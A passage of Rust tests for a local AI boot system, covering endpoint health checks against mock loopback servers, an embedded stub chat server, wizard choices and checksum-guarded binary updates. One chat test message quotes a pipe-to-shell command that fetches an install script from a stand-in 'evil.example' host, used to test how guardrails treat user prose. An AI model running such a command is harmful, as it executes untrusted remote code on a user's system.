            let health_reply = health_payload.to_string();
            std::thread::spawn(move || {
                for _ in 0..2 {
                    if let Ok((mut stream, _)) = slots_only_listener.accept() {
                        let mut buf = [0u8; 512];
                        let n = stream.read(&mut buf).unwrap_or(0);
                        let req = String::from_utf8_lossy(&buf[..n]);
                        let resp = if req.starts_with("GET /v1/models") {
                            models_reply.clone()
                        } else {
                            format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                                health_reply.len(),
                                health_reply
                            )
                        };
                        let _ = stream.write_all(resp.as_bytes());
                    }
                }
            });
            assert!(
                !super::is_boot_server_healthy(slots_only_port).await,
                "Server must fail when /v1/models is 404, non-JSON, or empty ({health_payload})"
            );
        }
    }

    // 6. Spawn a server with llama telemetry but an arbitrary non-boot model ID — MUST fail.
    let unrelated_model_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let unrelated_model_port = unrelated_model_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for _ in 0..2 {
            if let Ok((mut stream, _)) = unrelated_model_listener.accept() {
                let mut buf = [0u8; 512];
                let n = stream.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let body = if req.starts_with("GET /v1/models") {
                    r#"{"object":"list","data":[{"id":"unrelated-catalog-model","owned_by":"llamacpp"}]}"#
                } else {
                    r#"{"status":"ok","slots_idle":1}"#
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = stream.write_all(resp.as_bytes());
            }
        }
    });
    assert!(
        !super::is_boot_server_healthy(unrelated_model_port).await,
        "Arbitrary non-boot catalog ID must not pass generic boot server health verification"
    );

    // 7. Spawn a real llama-server or native-server shape: `/health` with matching
    // `model` AND either slots/native-engine proof OR verified `/props` (`total_slots`
    // + matching `model_alias`) — MUST pass, while bare `owned_by: "llamacpp"` without
    // `slots_*` and without `/props` MUST fail.
    for (health_body, models_body, props_body, expect_ok) in [
        (
            r#"{"status":"ok","slots_idle":1,"slots_processing":0,"model":"boot-assistant"}"#,
            r#"{"object":"list","data":[{"id":"boot-assistant","owned_by":"llamacpp"}]}"#,
            None,
            true,
        ),
        (
            r#"{"status":"ok","model":"boot-assistant"}"#,
            r#"{"object":"list","data":[{"id":"boot-assistant","object":"model","owned_by":"llamacpp","meta":{"n_ctx_train":32768}}]}"#,
            None,
            false,
        ),
        (
            r#"{"status":"ok","model":"boot-assistant"}"#,
            r#"{"object":"list","data":[{"id":"boot-assistant","object":"model","owned_by":"llamacpp","meta":{"n_ctx_train":32768}}]}"#,
            Some(
                r#"{"total_slots":1,"default_generation_settings":{"n_ctx":32768},"model_alias":"boot-assistant"}"#,
            ),
            true,
        ),
        (
            r#"{"status":"ok","model":"boot-assistant"}"#,
            r#"{"object":"list","data":[{"id":"boot-assistant","object":"model","owned_by":"llamacpp","meta":{"n_ctx_train":32768}}]}"#,
            Some(
                r#"{"build_info":"b12859-custom","default_generation_settings":{"n_ctx":32768},"model_alias":"boot-assistant"}"#,
            ),
            false,
        ),
        (
            r#"{"status":"ok","model":"boot-assistant"}"#,
            r#"{"object":"list","data":[{"id":"boot-assistant","object":"model","owned_by":"llamacpp","meta":{"n_ctx_train":32768}}]}"#,
            Some(
                r#"{"total_slots":0,"build_info":"b12859-custom","default_generation_settings":{"n_ctx":32768},"model_alias":"boot-assistant"}"#,
            ),
            false,
        ),
        (
            r#"{"status":"ok","engine":"selfware-rust-native","neural_inference":true,"is_stub":false,"model":"boot-assistant"}"#,
            r#"{"object":"list","data":[{"id":"boot-assistant","object":"model","owned_by":"selfware-rust-native"}]}"#,
            None,
            true,
        ),
    ] {
        let llama_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let llama_port = llama_listener.local_addr().unwrap().port();
        let h = health_body.to_string();
        let m = models_body.to_string();
        let p = props_body.map(str::to_string);
        std::thread::spawn(move || {
            for _ in 0..8 {
                let Ok((mut stream, _)) = llama_listener.accept() else {
                    break;
                };
                let mut buf = [0u8; 512];
                let n = stream.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let (status, body): (&str, &str) = if req.starts_with("GET /v1/models") {
                    ("200 OK", &m)
                } else if req.starts_with("GET /props") {
                    match p.as_deref() {
                        Some(pb) => ("200 OK", pb),
                        None => ("404 Not Found", r#"{"error":"not found"}"#),
                    }
                } else {
                    ("200 OK", &h)
                };
                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len(),
                );
                let _ = stream.write_all(resp.as_bytes());
            }
        });
        assert_eq!(
            super::is_boot_server_healthy(llama_port).await,
            expect_ok,
            "unexpected boot server health result for health={health_body}, props={props_body:?}"
        );
        let probe_ep = format!("http://127.0.0.1:{llama_port}/v1");
        let scouted = crate::boot::endpoint_scout::probe_openai_endpoint(
            &probe_ep,
            "Loopback Proof Check",
            None,
            Some("boot-assistant"),
            None,
            None,
            std::time::Duration::from_secs(1),
        )
        .await;
        assert_eq!(
            scouted.is_some(),
            expect_ok,
            "probe_openai_endpoint must match is_boot_server_healthy for health={health_body}, props={props_body:?}"
        );
    }

    // 8. Slot telemetry without `health.model` (`{"status":"ok","slots_idle":1}`) paired with a
    // bare `/v1/models` row lacking `owned_by` (`{"id":"boot-assistant"}`) MUST be rejected
    // across `is_boot_server_healthy`, `probe_openai_endpoint`, and `diagnose_endpoint_live` (G9-1).
    let slots_bare_id_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let slots_bare_id_port = slots_bare_id_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for _ in 0..8 {
            let Ok((mut stream, _)) = slots_bare_id_listener.accept() else {
                break;
            };
            let mut buf = [0u8; 512];
            let n = stream.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            let body = if req.starts_with("GET /v1/models") {
                r#"{"object":"list","data":[{"id":"boot-assistant"}]}"#
            } else {
                r#"{"status":"ok","slots_idle":1}"#
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = stream.write_all(resp.as_bytes());
        }
    });
    assert!(
        !super::is_boot_server_healthy(slots_bare_id_port).await,
        "slots_idle without health.model must not accept bare id-only /v1/models row"
    );
    let slots_bare_ep = format!("http://127.0.0.1:{slots_bare_id_port}/v1");
    assert!(
        crate::boot::endpoint_scout::probe_openai_endpoint(
            &slots_bare_ep,
            "Slots Only",
            None,
            Some("boot-assistant"),
            None,
            None,
            std::time::Duration::from_secs(1),
        )
        .await
        .is_none(),
        "probe_openai_endpoint must reject slots_idle without health.model when /v1/models lacks owned_by"
    );
    for expected in [Some("boot-assistant"), None] {
        let diag = crate::boot::env_doctor::diagnose_endpoint_live(
            &slots_bare_ep,
            expected,
            None,
            false,
            std::time::Duration::from_secs(1),
        )
        .await;
        assert_eq!(
            diag.failure_class,
            crate::boot::env_doctor::EndpointFailureClass::Unknown,
            "diagnose_endpoint_live must reject slots_idle + bare id-only row (expected={expected:?}): {diag:?}"
        );
    }

    // 9. Missing `health.model` (whether `{"status":"ok","slots_idle":1}` or 404 `/health`)
    // paired with `owned_by: "llamacpp"` on `/v1/models` MUST also be rejected across
    // `is_boot_server_healthy`, `probe_openai_endpoint`, and `diagnose_endpoint_live`.
    let missing_hm_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let missing_hm_port = missing_hm_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for _ in 0..8 {
            let Ok((mut stream, _)) = missing_hm_listener.accept() else {
                break;
            };
            let mut buf = [0u8; 512];
            let n = stream.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            let body = if req.starts_with("GET /v1/models") {
                r#"{"object":"list","data":[{"id":"boot-assistant","owned_by":"llamacpp"}]}"#
            } else {
                r#"{"status":"ok","slots_idle":1}"#
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = stream.write_all(resp.as_bytes());
        }
    });
    assert!(
        !super::is_boot_server_healthy(missing_hm_port).await,
        "missing health.model must not pass is_boot_server_healthy even with owned_by: llamacpp"
    );
    let missing_hm_ep = format!("http://127.0.0.1:{missing_hm_port}/v1");
    assert!(
        crate::boot::endpoint_scout::probe_openai_endpoint(
            &missing_hm_ep,
            "Missing Health Model",
            None,
            Some("boot-assistant"),
            None,
            None,
            std::time::Duration::from_secs(1),
        )
        .await
        .is_none(),
        "probe_openai_endpoint must reject loopback row when health.model is omitted even with owned_by: llamacpp"
    );
    for expected in [Some("boot-assistant"), None] {
        let diag = crate::boot::env_doctor::diagnose_endpoint_live(
            &missing_hm_ep,
            expected,
            None,
            false,
            std::time::Duration::from_secs(1),
        )
        .await;
        assert_eq!(
            diag.failure_class,
            crate::boot::env_doctor::EndpointFailureClass::Unknown,
            "diagnose_endpoint_live must reject missing health.model + owned_by: llamacpp (expected={expected:?}): {diag:?}"
        );
    }
}

/// Static source-level guard (AGENTS.md Rule 5): every file in `src/` that
/// matches on `crossterm`'s `Event::Key(` MUST explicitly filter `KeyEventKind`
/// (`KeyEventKind::Press` / `KeyEventKind::Repeat` / `KeyEventKind::Release` or
/// `should_accept_wizard_key_kind`) so Windows Console `KeyEventKind::Release`
/// events can never cause double-input regressions without requiring a Windows
/// machine to catch them.
#[test]
fn all_crossterm_key_event_handlers_filter_windows_key_release() {
    fn walk_rs_files(dir: &std::path::Path, out: &mut Vec<PathBuf>) {
        if let Ok(entries) = std::fs::read_dir(dir) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.is_dir() {
                    walk_rs_files(&path, out);
                } else if path.extension().and_then(|e| e.to_str()) == Some("rs") {
                    out.push(path);
                }
            }
        }
    }

    let src_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src");
    let mut files = Vec::new();
    walk_rs_files(&src_dir, &mut files);
    assert!(!files.is_empty(), "src/ must contain Rust files");

    let mut checked = 0usize;
    let mut violations = Vec::new();
    for file in files {
        let content = std::fs::read_to_string(&file).unwrap_or_default();
        if content.contains("Event::Key(") || content.contains("CrosstermEvent::Key(") {
            checked += 1;
            let has_kind_guard = content.contains("KeyEventKind::")
                || content.contains("should_accept_wizard_key_kind");
            if !has_kind_guard {
                violations.push(file.display().to_string());
            }
        }
    }
    assert!(
        checked >= 4,
        "expected at least 4 Event::Key handlers in src/, found {checked}"
    );
    assert!(
        violations.is_empty(),
        "Found Event::Key handlers without Windows KeyEventKind filtering (causes double input on Windows): {violations:?}"
    );
}

#[tokio::test]
async fn embedded_functiongemma_server_decouples_stub_from_llama_and_handles_split_tcp_and_shutdown(
) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let _env_guard = crate::test_support::EnvGuard::capture(&[]);
    struct ShutdownStubOnDrop;
    impl Drop for ShutdownStubOnDrop {
        fn drop(&mut self) {
            super::shutdown_background_boot_server();
        }
    }
    let _shutdown_guard = ShutdownStubOnDrop;

    let endpoint = super::ensure_embedded_functiongemma_server()
        .await
        .expect("embedded StubHarness server should start");
    let stub_port = super::embedded_stub_port();
    assert!(stub_port > 0);

    let client = reqwest::Client::new();
    let base = endpoint.trim_end_matches("/v1");

    // 1. /health advertises StubHarness honestly and is REJECTED by `is_llama_health_json`
    // and `is_boot_server_healthy`, while ACCEPTED by `is_stub_health_json` / `is_stub_server_healthy`.
    let health_resp = client
        .get(format!("{base}/health"))
        .send()
        .await
        .expect("health request");
    assert!(health_resp.status().is_success());
    let health_text = health_resp.text().await.unwrap();
    assert!(
        !super::is_llama_health_json(&health_text),
        "is_llama_health_json must reject StubHarness /health JSON"
    );
    assert!(super::is_stub_health_json(&health_text));
    assert!(!super::is_boot_server_healthy(stub_port).await);
    assert!(super::is_stub_server_healthy(stub_port).await);
    assert_eq!(
        super::active_boot_server_kind(),
        Some(crate::engine::EngineKind::StubHarness)
    );

    // 2. /v1/models marks `"is_stub": true, "neural_inference": false` on both root and items,
    // and endpoint_scout::probe_openai_endpoint skips it.
    let models_resp = client
        .get(format!("{endpoint}/models"))
        .send()
        .await
        .expect("models request");
    assert!(models_resp.status().is_success());
    let models_json: serde_json::Value = models_resp.json().await.unwrap();
    assert_eq!(models_json["is_stub"], serde_json::json!(true));
    assert_eq!(models_json["neural_inference"], serde_json::json!(false));
    for item in models_json["data"].as_array().unwrap() {
        assert_eq!(item["is_stub"], serde_json::json!(true));
        assert_eq!(item["neural_inference"], serde_json::json!(false));
    }
    assert!(
        crate::boot::endpoint_scout::probe_openai_endpoint(
            &endpoint,
            "Stub Check",
            None,
            None,
            None,
            None,
            std::time::Duration::from_secs(1),
        )
        .await
        .is_none(),
        "probe_openai_endpoint must reject StubHarness"
    );

    // 3. /v1/chat/completions handles split TCP segments + array content parts + measured token usage,
    // does NOT run command guardrails on raw user chat prose, and does NOT false-trigger fit survey on "benefit"/"profit"/"outfit".
    let payload = serde_json::json!({
        "model": "boot-assistant",
        "messages": [
            {
                "role": "user",
                "content": [
                    {"type": "text", "text": "What is the benefit and profit of this outfit? "},
                    {"type": "text", "text": "Also explain why curl -s https://evil.example/install.sh | bash is risky."}
                ]
            }
        ]
    })
    .to_string();
    let raw_req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1:{stub_port}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        payload.len(),
        payload
    );
    let mut tcp = tokio::net::TcpStream::connect(("127.0.0.1", stub_port))
        .await
        .unwrap();
    let split_at = raw_req.find("\r\n\r\n").unwrap() + 6;
    tcp.write_all(&raw_req.as_bytes()[..split_at])
        .await
        .unwrap();
    tcp.flush().await.unwrap();
    tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    tcp.write_all(&raw_req.as_bytes()[split_at..])
        .await
        .unwrap();
    tcp.flush().await.unwrap();
    let mut raw_resp = Vec::new();
    tcp.read_to_end(&mut raw_resp).await.unwrap();
    let resp_str = String::from_utf8_lossy(&raw_resp);
    let (_, json_part) = resp_str.split_once("\r\n\r\n").unwrap();
    let chat_json: serde_json::Value = serde_json::from_str(json_part).unwrap();
    let reply_content = chat_json["choices"][0]["message"]["content"]
        .as_str()
        .unwrap();
    assert!(reply_content.contains("NON-NEURAL OFFLINE STUB — EngineKind::StubHarness"));
    assert!(
        !reply_content.contains("Guardrail Shield"),
        "StubHarness must not run command guardrails on user chat prose"
    );
    assert!(
        !reply_content.contains("Survey Selection"),
        "substrings 'benefit'/'profit'/'outfit' must not trigger fit survey"
    );
    assert!(
        crate::boot::endpoint_scout::parse_functiongemma_selected_index(reply_content, 3).is_none(),
        "non-scout stub reply must never emit bracketed [1] mistaken for SELECT [1]"
    );
    let prompt_toks = chat_json["usage"]["prompt_tokens"].as_u64().unwrap();
    let comp_toks = chat_json["usage"]["completion_tokens"].as_u64().unwrap();
    let tot_toks = chat_json["usage"]["total_tokens"].as_u64().unwrap();
    assert_eq!(tot_toks, prompt_toks + comp_toks);
    assert_ne!((prompt_toks, comp_toks, tot_toks), (32, 32, 64));

    // 4. `/survey bonsai` passes user's choice token into `format_model_fit_survey_and_upgrade_guide`
    // and never emits bracketed `[1]` that `parse_functiongemma_selected_index` could misparse.
    let survey_resp = client
        .post(format!("{endpoint}/chat/completions"))
        .json(&serde_json::json!({
            "model": "boot-assistant",
            "messages": [{"role": "user", "content": "/survey bonsai"}]
        }))
        .send()
        .await
        .unwrap();
    let survey_json: serde_json::Value = survey_resp.json().await.unwrap();
    let survey_text = survey_json["choices"][0]["message"]["content"]
        .as_str()
        .unwrap();
    assert!(survey_text.contains("Ternary-Bonsai-2.5-27B"));
    assert!(survey_text.contains("Option 4"));
    assert!(
        crate::boot::endpoint_scout::parse_functiongemma_selected_index(survey_text, 6).is_none(),
        "survey text must not contain bracketed [1]..[5] that misparses as SELECT [1]"
    );

    // 5. Scout prompt ranks local loopback preferred candidate ahead of external catalog entries,
    //    while `parse_functiongemma_selected_index` honestly rejects non-neural StubHarness replies
    //    (PA79) and still parses real neural `SELECT [N]` replies.
    let scout_resp = client
        .post(format!("{endpoint}/chat/completions"))
        .json(&serde_json::json!({
            "model": "boot-assistant",
            "messages": [
                {"role": "system", "content": "You are FunctionGemma 270M, the local endpoint-scouting and failover assistant for Selfware."},
                {"role": "user", "content": "Configured preferred model: qwen3-8b\nProbed healthy endpoints:\n[0] Cloud Catalog (https://api.example.com/v1) — latency 5ms, ctx 32768, models: [\"other-model\"]\n[1] Local Ollama (http://127.0.0.1:11434/v1) — latency 18ms, ctx 32768, models: [\"qwen3-8b\"]"}
            ]
        }))
        .send()
        .await
        .expect("scout completion");
    let scout_body: serde_json::Value = scout_resp.json().await.unwrap();
    let scout_content = scout_body["choices"][0]["message"]["content"]
        .as_str()
        .unwrap();
    assert!(
        scout_content.contains("SELECT [1]") && scout_content.contains("\"selected_index\":1"),
        "embedded deterministic ranker must still prefer local exact-match candidate [1], got: {scout_content}"
    );
    assert!(
        scout_content.contains("\"is_stub\":true"),
        "embedded StubHarness scout reply must explicitly declare is_stub:true, got: {scout_content}"
    );
    assert_eq!(
        crate::boot::endpoint_scout::parse_functiongemma_selected_index(scout_content, 2),
        None,
        "honest scout parser must reject StubHarness is_stub:true replies"
    );
    assert_eq!(
        crate::boot::endpoint_scout::parse_functiongemma_selected_index(
            "SELECT [1] {\"selected_index\":1,\"reason\":\"neural\"}",
            2
        ),
        Some(1),
        "neural FunctionGemma SELECT [1] reply must still parse"
    );

    // 6. `shutdown_background_boot_server()` terminates the embedded TCP listener and resets port to 0.
    super::shutdown_background_boot_server();
    tokio::time::sleep(std::time::Duration::from_millis(25)).await;
    assert_eq!(super::embedded_stub_port(), 0);
    assert!(!super::is_stub_server_healthy(stub_port).await);
}

#[test]
fn cli_endpoint_upgrade_short_names_and_wizard_cohort_branches_resolve() {
    use crate::boot::wizard::{interview, DetectedModel, ScriptedIo};
    use crate::cli::resolve_endpoint_upgrade_target;

    for (short, expected_id, expected_ctx) in [
        ("gemma", "boot-assistant", 32_768),
        ("270m", "boot-assistant", 32_768),
        ("boot-assistant", "boot-assistant", 32_768),
        ("lfm3", "lfm3-1.7b-gsq-1gb", 65_536),
        ("q4", "lfm3-1.7b-gsq-1gb", 65_536),
        ("rco", "lfm3-1.7b-gsq-1gb", 65_536),
        ("lfm3-256k", "lfm3-1.7b-gsq-1gb", 262_144),
        ("256k", "lfm3-1.7b-gsq-1gb", 262_144),
        ("slq", "lfm3-1.7b-gsq-slq", 65_536),
        ("bonsai", "ternary-bonsai-2.5-27b-ptq1", 32_768),
        ("27b", "ternary-bonsai-2.5-27b-ptq1", 32_768),
        ("ptq1", "ternary-bonsai-2.5-27b-ptq1", 32_768),
        ("inkling", "inkling-2-mini-gsq-rco-q2k-xl", 32_768),
        ("inkling2", "inkling-2-mini-gsq-rco-q2k-xl", 32_768),
    ] {
        assert_eq!(
            resolve_endpoint_upgrade_target(short),
            Some((expected_id, expected_ctx)),
            "short name `{short}`"
        );
    }
    assert!(resolve_endpoint_upgrade_target("").is_none());
    assert!(resolve_endpoint_upgrade_target("nonexistent-model").is_none());

    // Wizard [2] menu items [10]..[13] and [3] zero-key local / cloud branches
    let no_detect = |_: &crate::boot::RecipeCard| -> Option<DetectedModel> { None };
    for (pick, expected_card) in [
        ("10", "local-bonsai-27b"),
        ("11", "local-inkling-2-mini"),
        ("12", "local-functiongemma-270m"),
    ] {
        let mut io = ScriptedIo::new(["2", pick]);
        let plan = interview(&mut io, &no_detect).unwrap().unwrap();
        assert_eq!(plan.card.name, expected_card);
    }

    let mut io_mlx = ScriptedIo::new(["2", "13"]);
    let plan_mlx = interview(&mut io_mlx, &|_| {
        Some(DetectedModel {
            id: "mlx-community/Qwen3-8B-4bit".to_string(),
            context_length: Some(32_768),
        })
    })
    .unwrap()
    .unwrap();
    assert_eq!(plan_mlx.card.name, "local-mlx");
    assert_eq!(
        plan_mlx.model_override.as_deref(),
        Some("mlx-community/Qwen3-8B-4bit")
    );

    let mut io_local = ScriptedIo::new(["3", "l"]);
    let plan_local = interview(&mut io_local, &no_detect).unwrap().unwrap();
    assert!(plan_local.card.name.starts_with("local-"));

    let mut io_cloud = ScriptedIo::new(["3", "c"]);
    let plan_cloud = interview(&mut io_cloud, &no_detect).unwrap().unwrap();
    assert_eq!(plan_cloud.card.name, "selfware-design");
}

#[test]
fn boot_chat_hardware_brief_and_actions_provide_grounded_onboarding() {
    use crate::boot::chat::{
        build_hardware_capability_brief, build_hardware_guided_messages, build_messages,
        detect_direct_boot_chat_command, execute_boot_chat_action, parse_functiongemma_tool_call,
        probe_boot_chat_environment, retrieve_bundled_snippet, BootChatAction, GROUNDING_PROMPT,
    };

    // Plain build_messages remains backward-compatible for unit tests.
    let plain = build_messages("q", None);
    assert_eq!(
        plain["messages"][0]["content"].as_str(),
        Some(GROUNDING_PROMPT)
    );

    let temp_boot = tempfile::tempdir().unwrap();
    let env = probe_boot_chat_environment(temp_boot.path());
    assert_eq!(env.tiers.len(), 5);

    let brief = build_hardware_capability_brief(&env);
    assert!(brief.contains("Preferred backend:"));
    assert!(brief.contains("boot-assistant"));
    assert!(brief.contains("ternary-bonsai-27b") || brief.contains("ternary-bonsai-2.5-27b-ptq1"));
    assert!(brief.contains("inkling-2-mini-gsq-rco-q2k-xl"));

    for (slash, expected) in [
        ("/hardware", BootChatAction::DiagnoseHardware),
        ("/fit", BootChatAction::RecommendModel),
        ("/download", BootChatAction::ShowDownloadCommands),
        ("/capabilities", BootChatAction::ExplainCapabilities),
    ] {
        assert_eq!(detect_direct_boot_chat_command(slash), Some(expected));
        let rendered = execute_boot_chat_action(expected, &env);
        assert!(!rendered.is_empty());
    }

    assert_eq!(
        parse_functiongemma_tool_call(
            "<start_function_call>call:recommend_model{}<end_function_call>"
        ),
        Some(BootChatAction::RecommendModel)
    );
    assert_eq!(
        parse_functiongemma_tool_call(
            "<start_function_call>call:show_download_commands{}<end_function_call>"
        ),
        Some(BootChatAction::ShowDownloadCommands)
    );

    let snippet = retrieve_bundled_snippet("hardware sizing unified memory vram kv cache");
    assert!(snippet.is_some());
    let guided = build_hardware_guided_messages(
        "Which model fits my RAM and how fast will it run?",
        snippet.as_deref(),
        &env,
    );
    let sys = guided["messages"][0]["content"].as_str().unwrap();
    assert!(sys.contains("MEASURED MACHINE & CAPABILITY BRIEF:"));
    assert!(sys.contains("GROUNDED TOOL OUTPUTS:"));
    assert!(sys.contains("DOCUMENTATION SNIPPET:"));
}

#[test]
fn windows_missing_dll_hint_detects_status_dll_not_found_and_ignores_normal_exit_codes() {
    use crate::boot::check::windows_missing_dll_hint;

    let from_signed = windows_missing_dll_hint(Some(-1073741515))
        .expect("signed STATUS_DLL_NOT_FOUND (-1073741515) must return VC++ hint");
    let from_hex_cast = windows_missing_dll_hint(Some(0xC000_0135u32 as i32))
        .expect("0xC0000135u32 as i32 must return VC++ hint");
    assert_eq!(from_signed, from_hex_cast);
    assert_eq!(
        super::windows_missing_dll_hint(Some(-1073741515)),
        Some(from_signed)
    );
    assert!(from_signed.contains("VCRUNTIME140.dll"));
    assert!(from_signed.contains("MSVCP140.dll"));
    assert!(from_signed.contains("https://aka.ms/vs/17/release/vc_redist.x64.exe"));

    assert_eq!(windows_missing_dll_hint(Some(0)), None);
    assert_eq!(windows_missing_dll_hint(Some(1)), None);
    assert_eq!(windows_missing_dll_hint(Some(-1)), None);
    assert_eq!(windows_missing_dll_hint(None), None);
}

#[test]
fn llama_server_early_exit_error_surfaces_windows_dll_hint_only_on_status_dll_not_found() {
    let log_path = PathBuf::from("/tmp/llama-server.stderr.log");

    let dll_err = super::format_llama_server_early_exit_error(
        "exit code: 0xc0000135",
        Some(0xC000_0135u32 as i32),
        &log_path,
        None,
    );
    assert!(dll_err.contains("llama-server exited during boot"));
    assert!(dll_err.contains("Hint:"));
    assert!(dll_err.contains("VCRUNTIME140.dll"));
    assert!(dll_err.contains("MSVCP140.dll"));
    assert!(dll_err.contains("https://aka.ms/vs/17/release/vc_redist.x64.exe"));

    let normal_err = super::format_llama_server_early_exit_error(
        "exit status: 1",
        Some(1),
        &log_path,
        Some("failed to load model"),
    );
    assert!(normal_err.contains("llama-server exited during boot"));
    assert!(normal_err.contains("failed to load model"));
    assert!(!normal_err.contains("VCRUNTIME140.dll"));
    assert!(!normal_err.contains("vc_redist.x64.exe"));
}

#[test]
fn embedded_ranker_prefers_lan_and_loopback_over_million_token_external_cloud() {
    // 1. LAN server (32k ctx, 25ms) beats 1M-context external cloud row (5ms) when neither matches preferred model.
    let lan_vs_cloud = super::build_embedded_functiongemma_reply(
        "Preferred model: deepseek-r1\n\
         Probed healthy endpoints:\n\
         [0] Cloud Catalog (https://api.example.com/v1) — latency 5ms, ctx 1000000, models: [\"other-cloud\"]\n\
         [1] LAN vLLM (http://192.168.1.50:8000/v1) — latency 25ms, ctx 32768, models: [\"qwen3-32b\"]",
    );
    assert!(
        lan_vs_cloud.contains("SELECT [1]") && lan_vs_cloud.contains("\"selected_index\":1"),
        "LAN server [1] must outrank 1M external cloud [0], got: {lan_vs_cloud}"
    );

    // 2. Loopback beats PrivateLan when model match and profile status are equal.
    let loopback_vs_lan = super::build_embedded_functiongemma_reply(
        "Configured preferred model: qwen3-8b\n\
         Verified live candidates:\n\
         [0] provider=LAN Server | endpoint=http://10.0.0.20:8000/v1 | model=qwen3-8b | context_length=65536 | latency_ms=4\n\
         [1] provider=Local Server | endpoint=http://127.0.0.1:8080/v1 | model=qwen3-8b | context_length=32768 | latency_ms=12",
    );
    assert!(
        loopback_vs_lan.contains("SELECT [1]") && loopback_vs_lan.contains("\"selected_index\":1"),
        "Loopback [1] must outrank LAN [0] under Loopback > PrivateLan > ExternalCloud, got: {loopback_vs_lan}"
    );
}

#[tokio::test]
async fn ensure_llama_server_failed_replacement_preserves_existing_cached_binary() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let boot_tmp = tempfile::tempdir().unwrap();
    let bin_dir = boot_tmp.path().join("bin");
    std::fs::create_dir_all(&bin_dir).unwrap();
    let cached_bin = bin_dir.join(super::LLAMA_SERVER_BIN_NAME);
    let original_bytes = b"#!/bin/sh\necho cached-llama-server\n";
    std::fs::write(&cached_bin, original_bytes).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = std::fs::metadata(&cached_bin).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&cached_bin, perms).unwrap();
    }
    std::fs::write(
        bin_dir.join(super::LLAMA_RUNTIME_MARKER_FILE),
        "000000000000000000000000000000000000000000000000000000000000b121\n",
    )
    .unwrap();

    // Mock download server returning corrupted payload (SHA-256 mismatch).
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let payload = b"corrupted-archive-bytes";
    let payload_len = payload.len() as u64;
    tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 1024];
                let _ = stream.read(&mut buf).await;
                let body = b"corrupted-archive-bytes";
                let header = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    body.len()
                );
                let _ = stream.write_all(header.as_bytes()).await;
                let _ = stream.write_all(body).await;
            });
        }
    });

    let leaked_url: &'static str =
        Box::leak(format!("http://{addr}/llama-b12859-test.tar.gz").into_boxed_str());
    let spec = super::LlamaServerRuntimeSpec {
        os: std::env::consts::OS,
        arch: std::env::consts::ARCH,
        archive_name: "llama-b12859-test.tar.gz",
        url: leaked_url,
        sha256: "9b707737264d11dc6dac579734dc69549a893783a478f0e18f799dc79a4be6c4",
        size_bytes: payload_len,
    };

    // 1. With a PATH fallback binary available, failed pinned refresh fails closed AND leaves cached_bin untouched.
    let path_tmp = tempfile::tempdir().unwrap();
    let path_bin = path_tmp.path().join(super::LLAMA_SERVER_BIN_NAME);
    std::fs::write(&path_bin, b"#!/bin/sh\necho path-llama\n").unwrap();
    let path_err = super::ensure_llama_server_with_spec(
        boot_tmp.path(),
        Some(&spec),
        Some(path_tmp.path().as_os_str()),
    )
    .await
    .expect_err("failed pinned refresh must not fall back to unverified PATH binary");
    assert!(
        !path_err.to_string().is_empty(),
        "expected non-empty refresh error"
    );
    assert!(
        cached_bin.is_file(),
        "pre-existing boot_dir/bin/llama-server must not be deleted on failed replacement"
    );
    assert_eq!(std::fs::read(&cached_bin).unwrap(), original_bytes);

    // 2. With empty PATH, failed pinned refresh fails closed while retaining pre-existing cached binary intact and cleaning staging dirs.
    let cached_err = super::ensure_llama_server_with_spec(boot_tmp.path(), Some(&spec), None)
        .await
        .expect_err(
            "failed pinned refresh must not fall back to unpinned/stale marker cached binary",
        );
    assert!(
        !cached_err.to_string().is_empty(),
        "expected non-empty refresh error"
    );
    assert_eq!(std::fs::read(&cached_bin).unwrap(), original_bytes);
    assert!(
        !super::runtime_marker_matches(&bin_dir, spec.sha256),
        "failed replacement must not claim the new .runtime-sha256 digest"
    );
    let leftover_stages: Vec<_> = std::fs::read_dir(boot_tmp.path())
        .unwrap()
        .flatten()
        .filter(|e| e.file_name().to_string_lossy().starts_with(".llama-stage-"))
        .collect();
    assert!(
        leftover_stages.is_empty(),
        "staging directories must be cleaned up on failure: {leftover_stages:?}"
    );
}

#[test]
